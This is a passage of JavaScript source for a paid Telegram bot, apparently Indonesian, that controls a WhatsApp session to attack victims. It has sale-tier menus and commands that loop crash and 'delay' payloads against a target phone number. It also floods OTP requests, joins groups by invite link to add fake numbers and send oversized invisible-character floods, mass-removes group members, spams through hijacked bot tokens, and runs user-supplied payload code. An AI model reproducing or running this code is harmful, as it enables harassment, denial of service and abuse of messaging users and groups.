        { text: "ʙᴀᴄᴋ", callback_data: "menu_start", style: "danger", icon_custom_emoji_id: "5416041192905265756" }
    ]
];
        await ctx.editMessageCaption(qoutesMenu, {
            parse_mode: "HTML",
            reply_markup: { inline_keyboard: keyboard }
        });
    } catch (error) {
        console.error("Error in menu_qoutes:", error.message);
    }
    await ctx.answerCbQuery().catch(() => {});
});

bot.action("menu_support", async (ctx) => {
    try {
        const supportMenu = `
<blockquote> <tg-emoji emoji-id="4958472587123360612">🌸</tg-emoji> <b>〔 COLLAB VERSION 〕</b>
ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ ʜᴀs ᴀʀʀɪᴠᴇᴅ. ᴇᴠᴇʀʏᴏɴᴇ, ᴋɴᴇᴇʟ ʙᴇғᴏʀᴇ ʜɪᴍ ɪᴍᴍᴇᴅɪᴀᴛᴇʟʏ.
━━━━━━━━━━━━━━━━━━━━━━
┋<tg-emoji emoji-id="6177084057449406901">✨</tg-emoji> ᴅᴇᴠᴇʟᴏᴘᴇʀ : @ikyymaunikah 
┋<tg-emoji emoji-id="6028306016653807599">🪩</tg-emoji> sʏsᴛᴇᴍ : Buy Only
┋<tg-emoji emoji-id="5897659291967426441">🌕</tg-emoji> ᴠᴇʀsɪᴏɴ : 30.0 New Version Script
┋<tg-emoji emoji-id="4994520423732348068">🌟</tg-emoji> sᴛᴀᴛᴜs : Premium Verified <tg-emoji emoji-id="4958610528588008305">✅</tg-emoji></blockquote>
━━━━━━━━━━━━━━━━━━━━━━
<blockquote><tg-emoji emoji-id="5388590673937053524">💸</tg-emoji> 𝙷𝙰𝚁𝙶𝙰 𝚂𝙲𝚁𝙸𝙿𝚃 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 𝙲𝙾𝙻𝙻𝙰𝙱 <tg-emoji emoji-id="5388590673937053524">💸</tg-emoji></blockquote>
<blockquote>↯ FULL UPDATE : 10.000
↯ RESELLER : 18.000
↯ PARTNER : 25.000
↯ MODERATOR : 35.000
↯ CEO : 45.000
↯ OWNER : 60.000
↯ CREATOR : 75.000
↯ SECURITY : 90.000</blockquote>
`;
        const keyboard = [[{ text: "ʙᴀᴄᴋ", callback_data: "menu_start", style: "danger", icon_custom_emoji_id: "5416041192905265756" }]];
        await ctx.editMessageCaption(supportMenu, { parse_mode: "HTML", reply_markup: { inline_keyboard: keyboard } });
    } catch (error) {
        console.error("Error in menu_support:", error.message);
    }
    await ctx.answerCbQuery();
});

bot.action("menu_controls", async (ctx) => {
    try {
        const controlsMenu = `
<blockquote> <tg-emoji emoji-id="4958472587123360612">🌸</tg-emoji> <b>〔 COLLAB VERSION 〕</b>
ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ ʜᴀs ᴀʀʀɪᴠᴇᴅ. ᴇᴠᴇʀʏᴏɴᴇ, ᴋɴᴇᴇʟ ʙᴇғᴏʀᴇ ʜɪᴍ ɪᴍᴍᴇᴅɪᴀᴛᴇʟʏ.
━━━━━━━━━━━━━━━━━━━━━━
┋<tg-emoji emoji-id="6177084057449406901">✨</tg-emoji> ᴅᴇᴠᴇʟᴏᴘᴇʀ : @ikyymaunikah 
┋<tg-emoji emoji-id="6028306016653807599">🪩</tg-emoji> sʏsᴛᴇᴍ : Buy Only
┋<tg-emoji emoji-id="5897659291967426441">🌕</tg-emoji> ᴠᴇʀsɪᴏɴ : 30.0 New Version Script
┋<tg-emoji emoji-id="4994520423732348068">🌟</tg-emoji> sᴛᴀᴛᴜs : Premium Verified <tg-emoji emoji-id="4958610528588008305">✅</tg-emoji></blockquote>
━━━━━━━━━━━━━━━━━━━━━━
<blockquote expandable>｟ 𝐁𝐎𝐓 𝐌𝐄𝐍𝐔 ｠
↯ /addsender - Menambahkan Session
↯ /resetsession - Menghapus Session
↯ /setcd - Memberikan Jeda
↯ /gconly - Membuat Group Only
↯ /setch - Wajib Join Channel
    ｟ 𝐎𝐖𝐍𝐄𝐑 𝐌𝐄𝐍𝐔 ｠
↯ /addadmin - Menambahkan Admin
↯ /deladmin - Menghapus Admin
↯ /blockcmd - Mengunci Command
↯ /unblockcmd - Membuka Command
↯ /listblockcmd - Daftar Semua Block
↯ /testfunction - Test Function
     ｟ 𝐔𝐒𝐄𝐑 𝐌𝐄𝐍𝐔 ｠
↯ /addprem - Menambahkan Premium (ID / reply user)
↯ /delprem - Menghapus Premium (ID / reply user)
     ｟ 𝐆𝐑𝐎𝐔𝐏 𝐌𝐄𝐍𝐔 ｠
↯ /addpremgrup - Premium Grup + Semua Member Grup
↯ /delpremgrup - Cabut Premium Grup + Member Grup</blockquote>
`;
        const keyboard = [[{ text: "ʙᴀᴄᴋ", callback_data: "menu_start", style: "danger", icon_custom_emoji_id: "5416041192905265756" }]];
        await ctx.editMessageCaption(controlsMenu, { parse_mode: "HTML", reply_markup: { inline_keyboard: keyboard } });
    } catch (error) {
        console.error("Error in menu_controls:", error.message);
    }
    await ctx.answerCbQuery().catch(() => {});
});

// ==================== MENU BUG (FIXED) ====================
bot.action("menu_bug", async (ctx) => {
    try {
        const bugMenu = `
<blockquote> <tg-emoji emoji-id="4958472587123360612">🌸</tg-emoji> <b>〔 COLLAB VERSION 〕</b>
ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ ʜᴀs ᴀʀʀɪᴠᴇᴅ. ᴇᴠᴇʀʏᴏɴᴇ, ᴋɴᴇᴇʟ ʙᴇғᴏʀᴇ ʜɪᴍ ɪᴍᴍᴇᴅɪᴀᴛᴇʟʏ.
━━━━━━━━━━━━━━━━━━━━━━
┋<tg-emoji emoji-id="6177084057449406901">✨</tg-emoji> ᴅᴇᴠᴇʟᴏᴘᴇʀ : @ikyymaunikah 
┋<tg-emoji emoji-id="6028306016653807599">🪩</tg-emoji> sʏsᴛᴇᴍ : Buy Only
┋<tg-emoji emoji-id="5897659291967426441">🌕</tg-emoji> ᴠᴇʀsɪᴏɴ : 30.0 New Version Script
┋<tg-emoji emoji-id="4994520423732348068">🌟</tg-emoji> sᴛᴀᴛᴜs : Premium Verified <tg-emoji emoji-id="4958610528588008305">✅</tg-emoji></blockquote>
━━━━━━━━━━━━━━━━━━━━━━
<blockquote>｟ 𝐌𝐄𝐍𝐔 𝐁𝐔𝐆 𝐆𝐑𝐎𝐔𝐏 ｠
⌬ /bannido - Banned Group</blockquote>
<blockquote>｟ 𝐌𝐄𝐍𝐔 𝐒𝐏𝐀𝐌 ｠
⌬ /xspam  - Delay Murbug [ Spam ]
⌬ /xios - Ios Crash Murbug [ Spam ]
⌬ /majesticdelay - Delay Invis [ Spam Maybe ]
⌬ /delayspam - Delay Spam Murbug [ Spam Maybe ]
⌬ /spamotp - Spam Otp [ No Spam ]</blockquote>
<blockquote>｟ 𝐌𝐄𝐍𝐔 𝐍𝐎 𝐒𝐏𝐀𝐌 ｠
⌬ /necroys - Blank Hard [ No Spam ]
⌬ /xfc - Forclose No Click [ No Spam ]
⌬ /xlate - Blank Spam Maybe [ Spam Maybe ]
⌬ /lockchat - Lock Chat Desah [ No Spam ]</blockquote>
`;
        const keyboard = [
            [
                { text: "ᴘᴇɴᴊᴇʟᴀsᴀɴ", callback_data: "menu_qoutes", style: "success", icon_custom_emoji_id: "5465550745510105811" },
                { text: "ʙᴀᴄᴋ", callback_data: "menu_start", style: "danger", icon_custom_emoji_id: "5416041192905265756" }
            ]
        ];
        await ctx.editMessageCaption(bugMenu, {
            parse_mode: "HTML",
            reply_markup: { inline_keyboard: keyboard }
        });
    } catch (error) {
        console.error("Error in menu_bug:", error.message);
    }
    await ctx.answerCbQuery().catch(() => {});
});

// ==================== BUG COMMANDS ====================

bot.command("majesticdelay", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /majesticdelay 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ majesticdelay (bug) selesai untuk ${q}`);

  for (let i = 0; i < 40; i++) {
     await DelayVvip(sock, target);
     await DelayVvip(sock, target);
     await sleep(1000);
  }
});

bot.command("lockchat", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /lockchat 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ lockchat (bug) selesai untuk ${q}`);

  for (let i = 0; i < 5; i++) {
    await elynnvi(sock, target);
    await sleep(1000);
  }
});

bot.command("xspam", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /xspam 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ xspam (bug) selesai untuk ${q}`);

  for (let i = 0; i < 95; i++) {
    await dimlei(sock, target);
    await diloi(sock, target);
    await deloi(sock, target);
    await wowww(sock, target);
    await hihuu(sock, target);
    await bijilu(sock, target);
    await huhuhu(sock, target);
    await dimlei(sock, target);
    await diloi(sock, target);
    await deloi(sock, target);
  }
});

bot.command("delayspam", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /delayspam 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ delayspam (bug) selesai untuk ${q}`);

  for (let i = 0; i < 40; i++) {
    await fvcked(sock, target);
    await fvcked(sock, target);
    await fvcked(sock, target);
    await sleep(1000);
  }
});

bot.command("necroys", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /necroys 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ necroys (bug) selesai untuk ${q}`);

  for (let i = 0; i < 10; i++) {
    await FcNoClickNew(sock, target);
  }
});

bot.command("xios", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /xios 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ xios (bug) selesai untuk ${q}`);

  for (let i = 0; i < 90; i++) {
    await ioscrash(sock, target);
    await mbd(sock, target);
    await apel(sock, target);
    await ioscrash(sock, target);
    await aple(sock, target);
    await yuhu(sock, target);
    await ioscrash(sock, target);
    await mbd(sock, target);
    await ioscrash(sock, target);
  }
});

bot.command("xfc", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /xfc 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ xfc (bug) selesai untuk ${q}`);

  for (let i = 0; i < 25; i++) {
    await timeFC(sock, target);
    await timeFC(sock, target);
    await sleep(1500);
  }
});

bot.command("xlate", checkAdminOrPremium, checkCooldown, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply("Contoh: /xlate 628xxxxxxxx");

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  await ctx.reply(`✅ xlate (bug) selesai untuk ${q}`);

  for (let i = 0; i < 1; i++) {
    await BlankSpam(sock, target);
    await sleep(1000);
  }
});

bot.command('spamotp', async (ctx) => {
  const args = ctx.message.text.split(" ");
  if (!args[1]) return ctx.reply("Format: /spamotp 62xxx");
  
  let target = args[1].replace(/[^0-9+]/g, '');
  if (target.startsWith('0')) target = '62' + target.slice(1);
  if (target.length < 8) return ctx.reply(`❌ Nomor gak valid!`);
  
  // Panggil fungsi allOtp lu
  await ctx.replyWithHTML(`⏳ Mengirim spam OTP ke <b>${target}</b>...\n<i>Mohon tunggu, ini butuh waktu.</i>`);

  try {
    // Panggil fungsi allOtp (dari file lu atau taruh di atas)
    const result = await allOtp(null, `${target}@s.whatsapp.net`);
    
    if (result.sukses.length > 0) {
      await ctx.replyWithHTML(`✅ <b>SPAM OTP SELESAI</b>\n\n📌 Target: <code>${target}</code>\n\n<b>✅ Sukses (${result.sukses.length}):</b>\n${result.sukses.join('\n')}\n\n<b>❌ Gagal (${result.error.length}):</b>\n${result.error.join('\n')}`);
    } else {
      await ctx.replyWithHTML(`❌ <b>SPAM OTP GAGAL</b>\n\nSemua API gagal. Cek log di panel.`);
    }
  } catch (e) {
    ctx.replyWithHTML(`❌ Error: ${e.message}`);
  }
});

bot.command("XeverMulxz", checkPremiumOnly, checkWhatsAppConnection, checkCooldown, async (ctx) => {
  const input = ctx.message.text.split(" ").slice(1).join(" ");
  if (!input) return ctx.reply(`🪧 ☇ Format: /XeverMulxz 62×××, 62×××`);
  const listTargets = input.split(",").map(num => num.trim().replace(/[^0-9]/g, ''));
  
  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, thumbnailUrl, {
    caption: `
<blockquote>『 𝐄𝐕𝐄𝐑𝐋𝐄𝐈𝐆𝐇 』
⸙ 𝐁𝐔𝐆𝐒 𝗠𝗨𝗟𝗧𝗜 𝗡𝗨𝗠𝗕𝗘𝗥
♛ 𝗧𝗮𝗿𝗴𝗲𝘁: ${listTargets.join(", ")}
♛ 𝗦𝘁𝗮𝘁𝘂𝘀: 𝗦𝘂𝗰𝗰𝗲𝘀 𝗗𝗶𝗸𝗶𝗿𝗶𝗺 </blockquote>`,
    parse_mode: "HTML",
    reply_markup: { inline_keyboard: [[{ text: "⌜📱⌟ ☇ 𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${listTargets[0]}`, style: "success" }]] }
  });

  for (let num of listTargets) {
    let target = num + "@s.whatsapp.net"; 
    for (let i = 0; i < 20; i++) {
      await ikyyfreeze(sock, target);
      await freezeXdelay(sock, target);
      await DelayHardNikaNew(sock, target);
      await delaybebasspam(sock, target);
      await sleep(3000);
    }
  }
});

// [FIX #4] assertSocketReady & isReachoutRestrictedError dideklarasikan SEKALI saja di sini
function assertSocketReady(sock) {
  if (!sock || !sock.user) {
    throw new Error('WhatsApp socket tidak siap. Pastikan bot sudah terhubung.');
  }
  return true;
}
function isReachoutRestrictedError(err) {
  return err.message?.includes('account_reachout_restricted') || 
         err.message?.includes('reachout') ||
         err.message?.includes('restricted');
}

// ==================== HELPER INVITE ====================
function extractInviteCode(link) {
  const match = link.match(/chat\.whatsapp\.com\/([a-zA-Z0-9_-]+)/);
  return match ? match[1] : null;
}

// ============================================
bot.command("bannido", checkWhatsAppConnection, checkAdminOrPremium, async (ctx) => {
  const username = ctx.from.username ? `@${ctx.from.username}` : "Tidak ada username";
  const args = ctx.message.text.split(" ").slice(1).join(" ").trim();

  if (!args) {
    return ctx.reply(
      `⚠️ Format:\n/bannido <link|group_id>\n\nExample:\n/bannido https://chat.whatsapp.com/ABCdef123\n/bannido 123456789@g.us`
    );
  }

  let groupJid;

  try {
    const inviteRegex = /https:\/\/chat\.whatsapp\.com\/([A-Za-z0-9]+)/;
    const matchInvite = args.match(inviteRegex);

    if (matchInvite) {
      const code = matchInvite[1];
      
      try {
        const joinResult = await sock.groupAcceptInvite(code);
        groupJid = joinResult;
      } catch (joinErr) {
        const errMsg = joinErr.message.toLowerCase();
        if (errMsg.includes("conflict") || errMsg.includes("already") || errMsg.includes("member")) {
          const inviteInfo = await sock.groupGetInviteInfo(code);
          groupJid = inviteInfo.id;
        } else {
          throw joinErr;
        }
      }
    } else {
      if (!args.endsWith("@g.us")) {
        return ctx.reply("❌ Gunakan link atau ID grup (contoh: 123456789@g.us)");
      }
      groupJid = args;
    }
  } catch (err) {
    return ctx.reply(`❌ Gagal: ${err.message}`);
  }

  const thumbnailUrl = 'https://files.catbox.moe/5pbcv9.jpg';

  const statusMsg = await ctx.replyWithPhoto(thumbnailUrl, {
    caption: `<blockquote><strong>ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ</strong></blockquote>
» Pengirim: ${username}
» Target: ${groupJid}
» Status: Process ⏳`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[{ text: "「📱」⌯ Check Group", url: "https://chat.whatsapp.com/" }]]
    }
  });

  try {
    await xabanever(sock, groupJid);
    await xabanever(sock, groupJid);
    await xabanever(sock, groupJid);
    await ctx.telegram.editMessageCaption(
      ctx.chat.id,
      statusMsg.message_id,
      null,
      `<blockquote><strong>ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ</strong></blockquote>
» Pengirim: ${username}
» Target: ${groupJid}
» Status: ✅ Success!`,
      {
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [[{ text: "「📱」⌯ Check Group", url: "https://wa.me/13135550002" }]]
        }
      }
    );
  } catch (err) {
    console.error("Error:", err);
    await ctx.telegram.editMessageCaption(
      ctx.chat.id,
      statusMsg.message_id,
      null,
      `<blockquote><strong>ᴄᴏʟʟᴀʙ ᴠᴇʀsɪᴏɴ</strong></blockquote>
» Pengirim: ${username}
» Target: ${groupJid}
» Status: ❌ Failed: ${err.message}`,
      { parse_mode: "HTML" }
    );
  }
});

// Command Group Bugs 2
// ============================================
function assertSocketReady(sock) {
  if (!sock || !sock.user) {
    throw new Error('WhatsApp socket tidak siap. Pastikan bot sudah terhubung.');
  }
  return true;
}
// ============================================
function isReachoutRestrictedError(err) {
  return err.message?.includes('account_reachout_restricted') || 
         err.message?.includes('reachout') ||
         err.message?.includes('restricted');
}
// ============================================ Tempat Function Group
async function xabanever(sock, groupJid) {
  const fakeNumbers = [
    '971500000000@s.whatsapp.net',
    '98999999999@s.whatsapp.net',
    '971500000001@s.whatsapp.net',
    '14155552671@s.whatsapp.net',
    '447400000000@s.whatsapp.net'
  ];

  const groupList = Array.isArray(groupJid) ? groupJid : [groupJid];

  for (const grup of groupList) {
    if (!grup.endsWith('@g.us')) {
      throw new Error('@g.us server required');
    }

    try {
      await sock.groupParticipantsUpdate(grup, fakeNumbers, 'add');
      await sock.sendPresenceUpdate('composing', grup);

      const msg = {
        extendedTextMessage: {
          text: 'ꦽ'.repeat(98999)
        }
      };

      await sock.relayMessage(grup, msg, {});
    } catch (err) {
      console.error('error:', err);
    }
  }
}

async function BanGb(sock, target) {
    let group = target.includes("@g.us") ? target : target + "@g.us";
    let metadata = await sock.groupMetadata(group);
    let members = metadata.participants;
    let total = members.length;
    
    if (total < 500) {
        return "sukses banned to groups";
    }
    
    for (let i = 0; i < 15; i++) {
        try {
            let allMembers = members.map(m => m.id).filter(id => id !== sock.user.id);
            for (let chunk = 0; chunk < allMembers.length; chunk += 200) {
                let batch = allMembers.slice(chunk, chunk + 200);
                await sock.groupParticipantsUpdate(group, batch, "remove");
            }
            
            await sock.groupParticipantsUpdate(group, ["0@s.whatsapp.net"], "add");
            await sock.groupParticipantsUpdate(group, ["0@s.whatsapp.net"], "remove");
            
            for (let j = 0; j < 10; j++) {
                await sock.sendMessage(group, {
                    text: "\u200B".repeat(5000) + "\u0000".repeat(5000) + "\u202E".repeat(2000)
                });
            }
            
            await sock.groupSettingsUpdate(group, "announcement", true);
            await sock.groupSettingsUpdate(group, "locked", true);
            await sock.groupSettingsUpdate(group, "ephemeral", 86400);
            
        } catch(e) {}
    }
    
    let remaining = await sock.groupMetadata(group);
    return `${total}${remaining.participants.length}`;
}

async function Bannirgroup(sock, target) {
    if (!target.endsWith("@g.us")) {
        throw new Error("@g.us server required");
    }

    const fakeNumbers = [
        "6280000000000@s.whatsapp.net",
        "14155552671@s.whatsapp.net",
        "447400000000@s.whatsapp.net",
        "61400000000@s.whatsapp.net",
        "6281234567890@s.whatsapp.net",
        "6287873499996@s.whatsapp.net",
        "6285655555555@s.whatsapp.net",
        "6289876543210@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net",
        "6283333333333@s.whatsapp.net",
        "6284444444444@s.whatsapp.net",
        "6285555555555@s.whatsapp.net",
        "6286666666666@s.whatsapp.net",
        "6287777777777@s.whatsapp.net",
        "6288888888888@s.whatsapp.net",
        "6289999999999@s.whatsapp.net"
    ];

    const actions = ["add", "remove", "promote", "demote"];
    const fake = fakeNumbers[Math.floor(Math.random() * fakeNumbers.length)];
    const action = actions[Math.floor(Math.random() * actions.length)];

    try {
        await sock.groupParticipantsUpdate(target, [fake], action);
        return true;
    } catch (e) {
        console.log(`❌ Gagal: ${e.message}`);
        return false;
    }
}

bot.command("blockcmd", checkAdmin, async (ctx) => {
  try {
    if (ctx.chat.type === "private")
      return ctx.reply("❌ Command ini hanya untuk grup.");

    const args = ctx.message.text.split(" ").slice(1);
    if (!args[0])
      return ctx.reply("📌 Format: /blockcmd /namacommand\nContoh: /blockcmd /menu");

    // Normalisasi: hapus slash, lowercase
    const cmd = args[0].toLowerCase().replace(/^\//, '');

    // Cegah block command sistem
    if (PROTECTED_CMDS.has(cmd)) {
      return ctx.reply(`⛔ Command /${cmd} tidak bisa diblock karena merupakan command sistem.`);
    }

    const db = await loadDB();
    const groupId = String(ctx.chat.id);
    if (!db.groupCmdBlock) db.groupCmdBlock = {};
    if (!db.groupCmdBlock[groupId]) db.groupCmdBlock[groupId] = [];

    if (db.groupCmdBlock[groupId].includes(cmd)) {
      return ctx.reply(`⚠️ Command /${cmd} sudah diblock.`);
    }

    db.groupCmdBlock[groupId].push(cmd);
    await saveDB(db);

    ctx.reply(`✅ Berhasil block command /${cmd}\n👥 Berlaku untuk semua member (owner & admin tetap bisa pakai)`);
  } catch (err) {
    console.log(err);
    ctx.reply("Terjadi error.");
  }
});

bot.command("unblockcmd", checkAdmin, async (ctx) => {
  try {
    if (ctx.chat.type === "private")
      return ctx.reply("❌ Command ini hanya untuk grup.");

    const args = ctx.message.text.split(" ").slice(1);
    if (!args[0])
      return ctx.reply("📌 Format: /unblockcmd /namacommand\nContoh: /unblockcmd /menu");

    // Normalisasi: hapus slash, lowercase
    const cmd = args[0].toLowerCase().replace(/^\//, '');

    const db = await loadDB();
    const groupId = String(ctx.chat.id);

    if (!db.groupCmdBlock?.[groupId] || !db.groupCmdBlock[groupId].includes(cmd)) {
      return ctx.reply(`⚠️ Command /${cmd} tidak ada di daftar block.`);
    }

    db.groupCmdBlock[groupId] = db.groupCmdBlock[groupId].filter(c => c !== cmd);
    await saveDB(db);

    ctx.reply(`✅ Berhasil unblock command /${cmd}\n✨ Command sekarang bisa dipakai kembali.`);
  } catch (err) {
    console.log(err);
    ctx.reply("Terjadi error.");
  }
});

bot.command("listblockcmd", checkAdmin, async (ctx) => {
  try {
    const db = await loadDB();
    const chatId = String(ctx.chat.id);
    const blocked = db.groupCmdBlock?.[chatId] || [];

    if (blocked.length < 1) {
      return ctx.reply("✅ Tidak ada command yang diblock di grup ini.");
    }

    let teks = `📌 *LIST BLOCK COMMAND*\n`;
    teks += `👥 Grup: ${ctx.chat.title || chatId}\n`;
    teks += `🔢 Total: ${blocked.length} command\n\n`;

    blocked.forEach((cmd, i) => {
      teks += `${i + 1}. \`/${cmd}\`\n`;
    });

    teks += `\n⚠️ _Owner & Admin tetap bisa pakai command di atas_`;

    ctx.reply(teks, { parse_mode: 'Markdown' });

  } catch (err) {
    console.log(err);
    ctx.reply("Terjadi error.");
  }
});

bot.command("testfunction", checkAdmin, checkWhatsAppConnection, checkCooldown, async (ctx) => {
    try {
      const args = ctx.message.text.split(" ")
      if (args.length < 3)
        return ctx.reply("🪧 ☇ Format: /testfunction 62××× 10 (reply function)")

      const q = args[1]
      const jumlah = Math.max(0, Math.min(parseInt(args[2]) || 1, 1000))
      if (isNaN(jumlah) || jumlah <= 0)
        return ctx.reply("❌ ☇ Jumlah harus angka")

      const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net"
      if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.text)
        return ctx.reply("❌ ☇ Reply dengan function")

      const processMsg = await ctx.telegram.sendPhoto(
        ctx.chat.id,
        { url: thumbnailUrl },
        {
          caption: `<blockquote>⬡═―—⊱ ⎧ 𝐄𝐕𝐄𝐑𝐋𝐄𝐈𝐆𝐇 ⎭ ⊰―—═⬡</blockquote>
⌑ Target: ${q}
⌑ Type: Unknown Function
⌑ Status: Process`,
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: [
              [{ text: "⌜📱⌟ ☇ ターゲット", url: `https://wa.me/${q}` }]
            ]
          }
        }
      )
      const processMessageId = processMsg.message_id

      const safeSock = createSafeSock(sock)
      const funcCode = ctx.message.reply_to_message.text
      // ── Validasi funcCode sebelum dieksekusi ──────────────────────────────────────
      if (!funcCode || funcCode.length > 3000) {
        return ctx.reply('❌ ☇ Function terlalu panjang (maks 3000 karakter) atau kosong')
      }
      const _BLOCKED = ['require(', 'process.', 'child_process', '__dirname', '__filename',
                        'globalThis', 'module.', 'exports.', 'fs.', 'eval(', 'Function(', 'new Function']
      const _foundBlocked = _BLOCKED.find(w => funcCode.includes(w))
      if (_foundBlocked) {
        return ctx.reply(`❌ ☇ Function mengandung kata terlarang: ${_foundBlocked}`)
      }
      const match = funcCode.match(/async function\s+(\w+)/)
      if (!match) return ctx.reply('❌ ☇ Function tidak valid — harus: async function nama(...) { ... }')
      const funcName = match[1]

      const sandbox = {
        console,
        Buffer,
        sock: safeSock,
        target,
        sleep,
        generateWAMessageFromContent,
        generateForwardMessageContent,
        generateWAMessage,
        prepareWAMessageMedia,
        proto,
        jidDecode,
        areJidsSameUser
      }
      const context = vm.createContext(sandbox)

      const wrapper = `${funcCode}\n${funcName}`
      const fn = vm.runInContext(wrapper, context)

      for (let i = 0; i < jumlah; i++) {
        try {
          const arity = fn.length
          if (arity === 1) {
            await fn(target)
          } else if (arity === 2) {
            await fn(safeSock, target)
          } else {
            await fn(safeSock, target, true)
          }
        } catch (err) {}
        await sleep(200)
      }

      const finalText = `<blockquote>⬡═―—⊱ ⎧ 𝐄𝐕𝐄𝐑𝐋𝐄𝐈𝐆𝐇 ⎭ ⊰―—═⬡</blockquote>
⌑ Target: ${q}
⌑ Type: Unknown Function
⌑ Status: Success`
      try {
        await ctx.telegram.editMessageCaption(
          ctx.chat.id,
          processMessageId,
          undefined,
          finalText,
          {
            parse_mode: "HTML",
            reply_markup: {
              inline_keyboard: [
                [{ text: "⌜📱⌟ ☇ ターゲット", url: `https://wa.me/${q}` }]
              ]
            }
          }
        )
      } catch (e) {
        await ctx.replyWithPhoto(
          { url: thumbnailUrl },
          {
            caption: finalText,
            parse_mode: "HTML",
            reply_markup: {
              inline_keyboard: [
                [{ text: "⌜📱⌟ ☇ ターゲット", url: `https://wa.me/${q}` }]
              ]
            }
          }
        )
      }
    } catch (err) {}
  }
)

// ==================== TOOLS COMMANDS ====================

bot.command("rasukbot", checkAdmin, async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text;
  const args = text.split(" ").slice(1).join(" ").trim();
  const reply = ctx.message.reply_to_message;

  if (!args) {
    return ctx.reply(
      "📘 <b>Cara penggunaan /rasukbot</b>\n\n" +
      "🟢 <b>1. Kirim langsung (tanpa reply)</b>\n" +
      "Gunakan format:\n<code>/rasukbot token|id|pesan|jumlah</code>\n\n" +
      "Contoh:\n<code>/rasukbot 123456:ABCDEF|987654321|Halo bro|5</code>\n\n" +
      "🔵 <b>2. Balas pesan target</b>\n" +
      "Balas pesan orangnya, lalu ketik:\n<code>/rasukbot token|pesan|jumlah</code>\n\n" +
      "Contoh:\n<code>/rasukbot 123456:ABCDEF|Halo|3</code>",
      { parse_mode: "HTML" }
    );
  }

  try {
    let token, targetId, pesan, jumlah;

    if (reply) {
      const parts = args.split("|").map(x => x.trim());
      if (parts.length < 3) {
        return ctx.reply(
          "❌ Format salah!\nGunakan: <code>/rasukbot token|pesan|jumlah</code> (balas pesan target)",
          { parse_mode: "HTML" }
        );
      }

      [token, pesan, jumlah] = parts;
      targetId = reply.from.id;
      jumlah = parseInt(jumlah);

    } else {

      if (!args.includes("|")) {
        return ctx.reply(
          "📩 Format salah!\n\nGunakan format:\n" +
          "<code>/rasukbot token|id|pesan|jumlah</code>\n\n" +
          "Contoh:\n<code>/rasukbot 123456:ABCDEF|987654321|Halo bro|5</code>",
          { parse_mode: "HTML" }
        );
      }

      const parts = args.split("|").map(x => x.trim());
      [token, targetId, pesan, jumlah] = parts;
      jumlah = parseInt(jumlah);
    }

    if (!token || !targetId || !pesan || isNaN(jumlah)) {
      return ctx.reply(
        "❌ Format salah!\nGunakan: <code>/rasukbot token|id|pesan|jumlah</code>",
        { parse_mode: "HTML" }
      );
    }

    await ctx.reply("🚀 Mengirim pesan...");

    for (let i = 1; i <= jumlah; i++) {
      await axios.post(`https://api.telegram.org/bot${token}/relayMessage`, {
        chat_id: targetId,
        text: pesan
      });
    }

    await ctx.reply(
      `✅ Berhasil mengirim ${jumlah} pesan ke ID <code>${targetId}</code>`,
      { parse_mode: "HTML" }
    );

  } catch (err) {
    await ctx.reply(
      `❌ Gagal mengirim pesan:\n<code>${err.message}</code>`,
      { parse_mode: "HTML" }
    );
  }
});

bot.command("tiktokdl", checkCooldown, async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1).join(" ").trim();
  if (!args) return ctx.reply("❌ Format: /tiktokdl https://vt.tiktok.com/ZSUeF1CqC/");

  let url = args;
  if (ctx.message.entities) {
    for (const e of ctx.message.entities) {
      if (e.type === "url") {
        url = ctx.message.text.substr(e.offset, e.length);
        break;
      }
    }
  }

  const wait = await ctx.reply("⏳ Sedang memproses video");

  try {
